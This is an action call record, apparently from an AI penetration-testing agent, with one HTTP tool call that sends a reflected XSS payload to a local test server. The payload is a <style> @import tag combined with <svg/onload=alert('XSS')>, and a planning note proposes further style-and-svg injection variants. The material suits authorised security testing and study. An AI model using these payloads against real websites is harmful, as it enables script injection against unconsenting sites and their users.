# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 验证\u003cstyle\u003e标签注入是否在现代浏览器中触发XSS执行或存在其他可利用上下文","directly_call_identifier":"verify_style_tag_xss_execution","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"XSS","method":"GET","query-params":"name=\u003cstyle\u003e@import 'data:text/css,body{background:red}'\u003c/style\u003e\u003csvg/onload=alert('XSS')\u003e","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32787/page"},"next_movements":[{"id":"test_css_expression_injection","op":"done"},{"content":"验证\u003cstyle\u003e+\u003csvg\u003e组合payload是否在响应中保留可执行结构并触发XSS","id":"verify_style_svg_combo_xss","op":"add"}]}
```

